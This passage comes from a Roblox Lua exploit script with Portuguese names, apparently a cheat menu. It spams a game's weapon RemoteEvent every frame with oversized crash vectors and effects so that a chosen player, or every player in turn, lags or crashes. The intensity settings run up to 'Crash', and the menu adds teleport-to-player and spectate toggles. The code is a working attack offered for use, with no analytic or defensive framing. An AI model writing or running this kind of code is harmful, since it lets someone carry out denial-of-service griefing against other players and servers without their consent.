selectedPlayer = player lagAtivo = true local frameCount = 0 local config = configs[intensidadeAtual] local targetFrames = 60 / config.fps lagConnection = RunService.Stepped:Connect(function() if not lagAtivo or not selectedPlayer then return end if selectedPlayer == LocalPlayer then return end frameCount = frameCount + 1 local character = selectedPlayer.Character if character and character:FindFirstChild("HumanoidRootPart") then for i = 1, config.multiplicador do local vetorlouco = GerarVetorCrash() local args = {[1] = character.HumanoidRootPart, [2] = character.HumanoidRootPart, [3] = vetorlouco, [4] = character.HumanoidRootPart.Position, [5] = LocalPlayer.Backpack:FindFirstChild("Assault") and LocalPlayer.Backpack.Assault:FindFirstChild("GunScript_Local") and LocalPlayer.Backpack.Assault.GunScript_Local:FindFirstChild("MuzzleEffect"), [6] = LocalPlayer.Backpack:FindFirstChild("Assault") and LocalPlayer.Backpack.Assault:FindFirstChild("GunScript_Local") and LocalPlayer.Backpack.Assault.GunScript_Local:FindFirstChild("ImpactEffect"), [7] = 0, [8] = 0, [9] = {[1] = false}, [10] = {[1] = 25 * config.multiplicador, [2] = Vector3.new(100 * config.multiplicador, 100 * config.multiplicador, 100 * config.multiplicador), [3] = BrickColor.new("Bright red"), [4] = 0.25, [5] = Enum.Material.SmoothPlastic, [6] = 0.25}, [11] = true, [12] = false} if ReplicatedStorage:FindFirstChild("RE") and ReplicatedStorage.RE:FindFirstChild("1Gu1n") then ReplicatedStorage.RE["1Gu1n"]:FireServer(unpack(args)) if intensidadeAtual == 4 and frameCount % 5 == 0 then for j = 1, 5 do task.spawn(function() ReplicatedStorage.RE["1Gu1n"]:FireServer(unpack(args)) end) end end end if intensidadeAtual == 1 and i < config.multiplicador then task.wait() end end end end) end local function DesativarLagPlayer() lagAtivo = false selectedPlayer = nil if lagConnection then lagConnection:Disconnect() lagConnection = nil end end local function AtivarLagAll() if lagAllConnection then lagAllConnection:Disconnect() end local frameCount = 0 local config = configs[intensidadeAtual] lagAllConnection = RunService.Stepped:Connect(function() if not lagAllAtivo then return end frameCount = frameCount + 1 local allPlayers = Players:GetPlayers() if #allPlayers < 2 then return end local numAlvos = intensidadeAtual == 4 and math.min(3, #allPlayers - 1) or 1 for alvosAtacados = 1, numAlvos do indice = indice + 1 if indice > #allPlayers then indice = 1 end local target = allPlayers[indice] if target == LocalPlayer then indice = indice + 1 if indice > #allPlayers then indice = 1 end target = allPlayers[indice] end if target and target.Character and target.Character:FindFirstChild("HumanoidRootPart") then for i = 1, config.multiplicador do local vetorlouco = GerarVetorCrash() local args = {[1] = target.Character.HumanoidRootPart, [2] = target.Character.HumanoidRootPart, [3] = vetorlouco, [4] = target.Character.HumanoidRootPart.Position, [5] = LocalPlayer.Backpack:FindFirstChild("Assault") and LocalPlayer.Backpack.Assault:FindFirstChild("GunScript_Local") and LocalPlayer.Backpack.Assault.GunScript_Local:FindFirstChild("MuzzleEffect"), [6] = LocalPlayer.Backpack:FindFirstChild("Assault") and LocalPlayer.Backpack.Assault:FindFirstChild("GunScript_Local") and LocalPlayer.Backpack.Assault.GunScript_Local:FindFirstChild("ImpactEffect"), [7] = 0, [8] = 0, [9] = {[1] = false}, [10] = {[1] = 25 * config.multiplicador, [2] = Vector3.new(100 * config.multiplicador, 100 * config.multiplicador, 100 * config.multiplicador), [3] = BrickColor.new("Bright red"), [4] = 0.25, [5] = Enum.Material.SmoothPlastic, [6] = 0.25}, [11] = true, [12] = false} if ReplicatedStorage:FindFirstChild("RE") and ReplicatedStorage.RE:FindFirstChild("1Gu1n") then ReplicatedStorage.RE["1Gu1n"]:FireServer(unpack(args)) if intensidadeAtual == 4 and frameCount % 3 == 0 then for j = 1, 8 do task.spawn(function() ReplicatedStorage.RE["1Gu1n"]:FireServer(unpack(args)) end) end end end end end end end) end local function ToggleLagAll(state) lagAllAtivo = state if state then AtivarLagAll() elseif lagAllConnection then lagAllConnection:Disconnect() lagAllConnection = nil end end local playerDropdown = OpTab:AddDropdown({Name = "Select Player", Options = getPlayerList(), Default = "", Callback = function(value) selectedPlayerName = value selectedPlayer = Players:FindFirstChild(value) end}) OpTab:AddButton({Name = "Update Player List", Callback = function() local list = getPlayerList() if playerDropdown then playerDropdown:Set(list) end end}) OpTab:AddButton({Name = "Go to Player", Callback = function() if selectedPlayer and selectedPlayer.Character and selectedPlayer.Character:FindFirstChild("HumanoidRootPart") then local hrp = LocalPlayer.Character:FindFirstChild("HumanoidRootPart") if hrp then hrp.CFrame = selectedPlayer.Character.HumanoidRootPart.CFrame end end end}) OpTab:AddToggle({Name = "Spectar Player", Default = false, Callback = function(value) local Camera = workspace.CurrentCamera local function UpdateCamera() if value then if selectedPlayer and selectedPlayer.Character then local humanoid = selectedPlayer.Character:FindFirstChild("Humanoid") if humanoid then Camera.CameraSubject = humanoid end end else if LocalPlayer.Character then local humanoid = LocalPlayer.Character:FindFirstChild("Humanoid") if humanoid then Camera.CameraSubject = humanoid end end end end if value then if not getgenv().CameraConnection then getgenv().CameraConnection = RunService.Heartbeat:Connect(UpdateCamera) end else if getgenv().CameraConnection then getgenv().CameraConnection:Disconnect() getgenv().CameraConnection = nil end UpdateCamera() end end}) local Section = OpTab:AddSection({"âŸ©  Bug âŸ¨"}) OpTab:AddDropdown({Name = "Intensidade do Bug", Options = {"Normal", "Intenso", "Extremo", "Crash"}, Default = "Normal", Callback = function(value) for i, config in pairs(configs) do if config.nome == value then intensidadeAtual = i break end end end}) OpTab:AddToggle({Name = "Bug Player", Default = false, Callback = function(value) if value then if selectedPlayer then AtivarLagPlayer(selectedPlayer) end else DesativarLagPlayer() end end})
